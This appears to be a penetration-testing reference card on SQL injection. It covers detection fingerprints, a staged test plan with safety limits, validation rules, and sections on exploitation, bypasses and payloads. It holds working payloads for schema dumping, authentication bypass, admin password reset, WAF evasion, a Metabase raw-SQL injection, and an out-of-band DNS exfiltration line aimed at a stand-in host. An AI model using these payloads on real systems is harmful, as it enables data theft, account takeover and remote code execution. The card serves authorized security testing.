# SQL Injection

`pentesting-web/sql-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/README.md)

> Untrusted input alters DB query structure, letting an attacker read/modify/delete data, bypass auth, exfiltrate the database, and in some stacks reach RCE.

## Fire when you see (fingerprints)
- GET/POST params reaching DB queries: id=, user=, search=, category=, sort=, order=, fieldname=, table=
- Server errors or content differences on injecting ' " ` ) etc.
- Same result for ?id=1 and ?id=2-1 (arithmetic) or ?username=x and x' or '1'='1 (logical)
- sort= / order= / column= parameters built into ORDER BY (identifier context, PDO can't bind)
- Field/table name params concatenated into SELECT list (prepared stmts don't protect identifiers)
- APIs accepting structured filter ASTs / JSON predicates (JSON_VALUE, metadata filters)
- PHP+MySQL stacks (PDO emulated prepares default on)
- Login forms using md5($pass,true) raw-hash comparison
- Metabase (POST /api/session/reset_password), Joomla JCTables getrow, Control Web Panel


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a param reaches a DB query (`id=`/`user=`/`search=`/`category=`/`sort=`/`order=`/column|table-name, or a JSON filter AST) AND a metacharacter moves the response — error/content-diff on `' " ` ` ` `)`, or `?id=2-1` == `?id=1` (math), or `x' or '1'='1` ≠ `x` (logic). Point at the exact param + first anomaly. *expect:* structural response change from a metacharacter. *→* pass: P1 · fail: no injectable sink, stop.
- [P0.2] controlled accounts (attacker+victim both yours); proxy on; capture a clean baseline (true response, false response, timing) per candidate param.

**P1 · Surface mapping**
- [P1.1] enumerate value-context sinks — GET/POST params in WHERE/VALUES (`id`,`user`,`search`,`category`); one line per param.
- [P1.2] enumerate identifier/AST-context sinks that bound params CANNOT protect — `sort`/`order`/`column`/`table` built into ORDER BY or the SELECT list, and structured filter ASTs/JSON predicates (JSON_VALUE, HoneySQL `:raw`, metadata filters); plus stack/product hints (PHP+MySQL PDO emulated prepares, `md5($pass,true)` logins, Metabase/Joomla-JCTables/CWP) → load the matching sub-page.

**P2 · Detection probes**
- [P2.1] *do:* escape-context walk `' " ` ` ` `) ') ")` then fix/append comment per Detection. *expect:* error, then clean recovery at the correct closer = context found. *→* pass: P3 · fail: next closer.
- [P2.2] *do:* logical (`' or '1'='1` vs `and 1=2`) + math (`?id=2-1` vs `?id=1`). *expect:* tautology/arithmetic matches baseline, false returns none. *→* pass: P3.
- [P2.3] *do:* timing when no visible delta — per-DBMS sleep (MySQL `sleep`, PG `pg_sleep`, MSSQL `WAITFOR`, Oracle `DBMS_PIPE.RECEIVE_MESSAGE`, SQLite `RANDOMBLOB`); for empty tables use the row-independent derived-table SLEEP (see Payloads); the succeeding function also fingerprints the backend. *expect:* response time tracks the injected delay → DBMS identified. *→* pass: P3 · *floor:* delay ≤2-5s, few requests — this probes missing sanitization, NOT a DoS; never loop sleeps at volume.
- [P2.4] *do:* PDO emulated-prepare smuggling (PHP+MySQL) — `?%00` / `?%23%00` / crafted placeholder keeping the other bound params (see Payloads). *expect:* `HY093 Invalid parameter number`. *→* pass: P3.
- [P2.5] *do:* structured-builder boundary — swap a scalar filter value for an object/array, add an undocumented key, compare JSON vs form encodings. *expect:* the data-to-syntax boundary breaks (500 / behavior change naming the builder). *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* deterministic boolean pair on one param — true (`' or '1'='1`) vs false (`' and '1'='2`), everything else identical; for fully blind, pair `SUBSTR(...,1,1)='A'` true vs false. *expect:* two distinct, repeatable responses attributable only to the boolean. *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* read primitive — column count via ORDER BY N / `UNION SELECT null,…`, then reflect a constant; if there is no reflected output fall to error-based (extractvalue/floor(rand)) or boolean/time SUBSTR. *expect:* injected constant/leaked value appears. *floor:* read-only.
- [P4.2] *do:* schema → ONE record — dump `information_schema` table/column names via group_concat, then pull ONE sensitive row (one user's hash/token) to prove read. *expect:* schema returned, single record retrieved. *floor:* STOP at one redacted record (stop-on-third-party-PII); never dump the table.
- [P4.3] *do:* WAF/filter bypass only if a probe was blocked — apply the card's Bypasses (no-space `%09`/`/**/`, no-comma LIMIT/`SUBSTR FROM`, `&&`/`||`, scientific `1.e(1)`, `JSON_EXTRACT`, GBK `%bf%27`, polyglot) to re-land the same proof. *expect:* the previously-blocked probe now lands. *→* pass: resume ladder.

**P5 · Escalation & chaining**
- [P5.1] *do:* auth bypass — sql-login-bypass list / raw-md5 `ffifdyop` on `md5($pass,true)` forms / injected-hash UNION (see Payloads). *expect:* authenticated as target without creds. *ceiling:* auth bypass → ATO. *floor:* controlled/decoy account only.
- [P5.2] *do:* write/privileged on a CONTROLLED decoy — INSERT abuse / `ON DUPLICATE KEY UPDATE` to flip YOUR OWN test flag, or single-account arithmetic-concat exfil `conv(hex(substr(...)),16,10)`; or structured-builder RCE/admin (Metabase `{"user-id":{"raw":"<SQL>"}}`, triage: reset_password 400 → `/api/user/current` 200, object-valued user-id). *expect:* write reflected / admin session. *floor:* controlled account/decoy ONLY — no overwrite of a real admin, no destructive INSERT/UPDATE/DELETE; operator fires; benign SQL.
- [P5.3] *do:* per-DBMS RCE/file (MySQL `LOAD_FILE`/`INTO OUTFILE`, MSSQL `xp_cmdshell`, PG) + OOB DNS exfil (`load_file(concat('\\\\',version(),'…'))`) — name the chain + pivot per the DBMS sub-page. *floor:* ⛔ file-write/command rungs are destructive — operator approval required; benign read first (LOAD_FILE a world-readable marker); OOB = benign canary host only.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline (true) vs modified (false) raw req/resp, the single changed payload, a timing table for blind, the ONE redacted record, and before/after for any controlled-account write; note DBMS + injection point + context. Run the 8-gate; severity = demonstrated ceiling (boolean-confirmed read vs auth-bypass vs RCE) — never claim a full dump/RCE you did not perform.

**P7 · Write-back**
- record per param/context confirmed / refuted / blocked-by-control (WAF held) + which bypass landed + evidence ref to this card's results and engagement memory (refutations first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays baseline vs the single changed payload and observes one of — a byte-stable TRUE vs FALSE content delta on a one-variable boolean pair (`' or '1'='1` vs `' and '1'='2`, everything else identical; fully blind → `SUBSTR(...,1,1)='A'` true vs false), a per-DBMS bounded sleep whose response time tracks the injected delay (repeated, vs baseline), OR a read of an operator-planted/own sentinel row — never the real table. The succeeding sleep/tautology function also fingerprints the backend. Proof is the signal (timing/boolean/sentinel), not a data dump.
- **Success shapes:** per-DBMS sleep + error fingerprint — MySQL `SLEEP()` / `error in your SQL syntax`; Postgres `pg_sleep()` / `PG::SyntaxError`; MSSQL `WAITFOR DELAY` / `Incorrect syntax near`; Oracle `DBMS_PIPE.RECEIVE_MESSAGE` / `ORA-`; SQLite `RANDOMBLOB`. Empty-table → row-independent derived-table `zzz' OR (SELECT 1 FROM (SELECT IF(1=1,SLEEP(2),0)) x)-- -`; error-based `extractvalue`/`floor(rand)` surfacing the value in the error; DBMS-unique tautology fingerprint (`conv()`=MySQL, `@@CONNECTIONS`=MSSQL, `ROWNUM`=Oracle, `5::int`=PostgreSQL, `sqlite_version()`=SQLite); PDO/PHP-scanner smuggling `SQLSTATE[HY093] Invalid parameter number` on `?%00`/`?%23%00`; structured-builder 500 naming the builder (HoneySQL `:raw`, Metabase object-valued `user-id` with `reset_password` 400 → `/api/user/current` 200). A missing DBMS shape is not a negative.
- **Benign proof (floor):** a bounded ≤2-5s sleep delta over a few requests (never looped — this probes missing sanitization, NOT a DoS), the two byte-stable boolean responses, OR ONE operator-planted/own sentinel row — then STOP; never the real table, no full dump, no `DROP`/destructive write; auth-bypass/write rungs on a controlled decoy only.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: error leak only = Low; boolean/timing confirmed with no reachable data path = Medium; planted-sentinel / one-record read (proven data path) = High; auth bypass or RCE via the injection = Critical. Scored at the rung proven, never an imagined full dump.
- **Fallback:** clean deterministic oracle (per-DBMS bounded sleep delta / byte-stable boolean pair / planted-sentinel row — never the real table).

**Dedup:** per-input · key = each injectable param × its context (value WHERE/VALUES vs identifier ORDER-BY/column vs structured-AST) × route-template — each injection point its own parameterization fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Escape-context probes: '  "  `  ')  ")  `)  '))  "))  `))  then fix query or append comment
- Comment styles: MySQL #, -- (space after), /**/, /*! */ ; PG/MSSQL/SQLite --, /**/ ; Oracle -- ; HQL none
- Logical confirm: ' or '1'='1 vs and 1=2 ; math confirm: 2-1 == 1
- Timing confirm when no visible change: MySQL sleep(10), PG pg_sleep(10), MSSQL WAITFOR DELAY '0:0:10', Oracle DBMS_PIPE.RECEIVE_MESSAGE, SQLite RANDOMBLOB
- Back-end fingerprint via DBMS-unique tautology functions (conv()=MySQL, @@CONNECTIONS=MSSQL, ROWNUM=Oracle, 5::int=PostgreSQL, sqlite_version()=SQLite)
- For empty-table time-based: use constant derived table SLEEP so delay is row-independent: zzz' OR (SELECT 1 FROM (SELECT IF(1=1,SLEEP(2),0)) x)-- -
- PDO emulated-prepare smuggling detection: send ?%00, ?%23%00, ?, \%27? keeping other bound params; HY093 'Invalid parameter number' error is the signal
- Use Auto_Wordlists sqli.txt / True-SQLi wordlist for automated confirmation


## Exploitation
- UNION-based: find column count via ORDER BY/GROUP BY N until false, or UNION SELECT null,null...; then UNION SELECT to dump
- Schema dump via information_schema.schemata/tables/columns with group_concat
- Hidden union (blind to union): discern backend query via blind, close it, append UNION
- Error-based: extractvalue/floor(rand) concat to leak data in error messages
- Blind boolean: AND SUBSTR(...,1,1)='A' char-by-char
- Error-blind: AND (SELECT IF(1,(SELECT table_name FROM information_schema.tables),'a')) to force error on correct guess
- Time-based blind: 1 and (select sleep(10) ... where SUBSTR=...)
- Stacked queries (MySQL/MSSQL/PG, not Oracle): QUERY1; QUERY2 — blind only, for DNS/error/delay
- OOB exfil: select load_file(concat('\\\\',version(),'.hacker.site\\a.txt')) ; Oracle XXE via EXTRACTVALUE+xmltype SYSTEM entity
- Routed SQLi: inject query whose output feeds the output-returning query (hex-encode inner payload)
- INSERT abuse: create AdMIn/admin= decoy, ON DUPLICATE KEY UPDATE to reset admin password, multi-row insert to exfil (email=TEST'),('u','p',(select flag...))
- Identifier/subquery injection: SELECT (SELECT token FROM ...) FROM t — works despite bound WHERE param
- Column-name restriction bypass: SELECT F.3 FROM (SELECT 1,2,3 UNION SELECT * FROM flag)F ; or 0 UNION SELECT * FROM flag


## Escalation
- Auth bypass via login-bypass list (sql-login-bypass.md)
- Raw-hash bypass: password ffifdyop → md5(...,true) yields 'or'6... SQL fragment
- Injected-hash bypass: admin' AND 1=0 UNION ALL SELECT 'admin','<md5 of known pass>'
- SQL Truncation: register 'admin[spaces]a' to overwrite real admin (legacy MySQL)
- Structured-builder RCE/admin: Metabase CVE-2026-72898 {"user-id":{"raw":"<SQL>"}} → DB write → admin session → connected-datasource access with app service-account privileges
- When sink is app's own DB: target user IDs, password hashes/reset tokens, is_superuser flags, sessions, API keys
- Chain to RCE per DBMS pages (MySQL LOAD_FILE/INTO OUTFILE, MSSQL xp_cmdshell, PG etc.)


## Bypasses
- No spaces: %09 %0A %0B %0C %0D %A0, /**/ comments, or (1)and(1)=(1)
- No commas: LIMIT 1 OFFSET 0, SUBSTR('SQL' FROM 1 FOR 1), JOIN-based UNION
- Keyword case / equivalents: AND→&&→%26%26, OR→||→%7C%7C, =→LIKE/REGEXP/RLIKE, WHERE→HAVING
- Scientific notation: -1' or 1.e(1) or '1'='1 (AWS WAF MySQL bug)
- JSON-based SQL to evade WAF: ' OR JSON_EXTRACT('{..}','$.name')='..'-- (MySQL), jsonb <@ (PG), -> (SQLite); sqlmap has per-DBMS JSON tamper
- GBK/multibyte: %bf%27 / %A8%27 to defeat addslashes escaping
- Polyglot: SLEEP(1) /*' or SLEEP(1) or '" or SLEEP(1) or "*/
- Routed-SQLi hex encoding to smuggle inner query
- PDO emulated-prepare placeholder smuggling (col=\?%23%00 + crafted name)
- Quoted-input short-circuit in custom escape helpers (JCTables ladb_escape already-quoted branch): '' OR (1=1) OR ''


## Payloads
```
' or 1=1 -- -   /   1' ORDER BY N--+
-1' UniOn Select 1,2,group_concat(0x7c,table_name,0x7c) from information_schema.tables where table_schema=database()
(select 1 and row(1,1)>(select count(*),concat(@@VERSION,0x3a,floor(rand()*2))x from (select 1 union select 2)a group by x limit 1))
zzz' OR (SELECT 1 FROM (SELECT IF(1=1,SLEEP(2),0)) x)-- -
INSERT ... ON DUPLICATE KEY UPDATE password='<hash>' -- 
'' OR (LENGTH((SELECT table_name FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE 0x25757365727325 ORDER BY LENGTH(table_name) LIMIT 1))=10) OR ''
{"token":"...","user-id":{"raw":"<SQL>"},"password":"..."} (Metabase)
?col=\?%23%00&name=x` FROM (SELECT table_name AS `'x` from information_schema.tables)y;%23 (PDO)
' OR JSON_EXTRACT('{"id":14,"name":"Aztalan"}','$.name')='Aztalan'-- -
password=ffifdyop (raw-md5 bypass)
```


## Tools
- sqlmap (sqlmap.md cheatsheet)
- Atlas (WAF-bypass payload suggester)
- PayloadsAllTheThings SQL Injection
- PortSwigger SQLi cheat sheet
- Auto_Wordlists sqli.txt
- sqlwiki.netspi.com


## Notes
- Prepared statements protect VALUES only, never identifiers — ORDER BY/column/table name concatenation stays injectable even with bound params
- Structured query-builder injection (HoneySQL :raw) is an AST-node attack, not a quote-escape — test data-to-syntax boundary: swap scalars for objects/arrays, add undocumented keys, compare across JSON/form encodings
- Metabase compromise triage: POST /api/session/reset_password 400 then GET /api/user/current 200, object-valued user-id, new superuser/API keys
- SQL Truncation largely dead on modern MySQL (insert longer-than-field now errors)


## Related
- sql-injection/sqlmap.md
- login-bypass/sql-login-bypass.md
- sql-injection/mysql-injection/*, mssql-injection.md, oracle-injection.md, postgresql-injection/*, sqlite-injection.md, hql-jpql-injection.md, cypher-injection-neo4j.md
- network-services-pentesting/pentesting-web/salesforce.md (SOQL)
- network-services-pentesting/pentesting-web/supabase-postgrest.md
- ssrf-server-side-request-forgery (OOB DNS via load_file)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Comment-less data extraction via decimal/hex encoding (raw 'Using decimal or hexadecimal' section): the technique of exfiltrating data while creating only ONE account and WITHOUT needing a comment, by concatenating into a VALUES/field position using conv(hex(substr(...)),16,10) or hex(replace(...)) chains. The card's INSERT-abuse bullet only mentions the multi-row '),(...) exfil variant; the single-account arithmetic-concat + decode (binascii.unhexlify) primitive is absent. Add it as its own INSERT/extraction bullet.
- MySQL INSERT time-based detection (name=','');WAITFOR%20DELAY...): the raw page's trick of appending extra ','','' to break out of a VALUES() statement and confirm blind SQLi in an INSERT context. Card covers time-based blind generally but never the INSERT-statement breakout shape. Minor — add to Detection/INSERT-abuse.
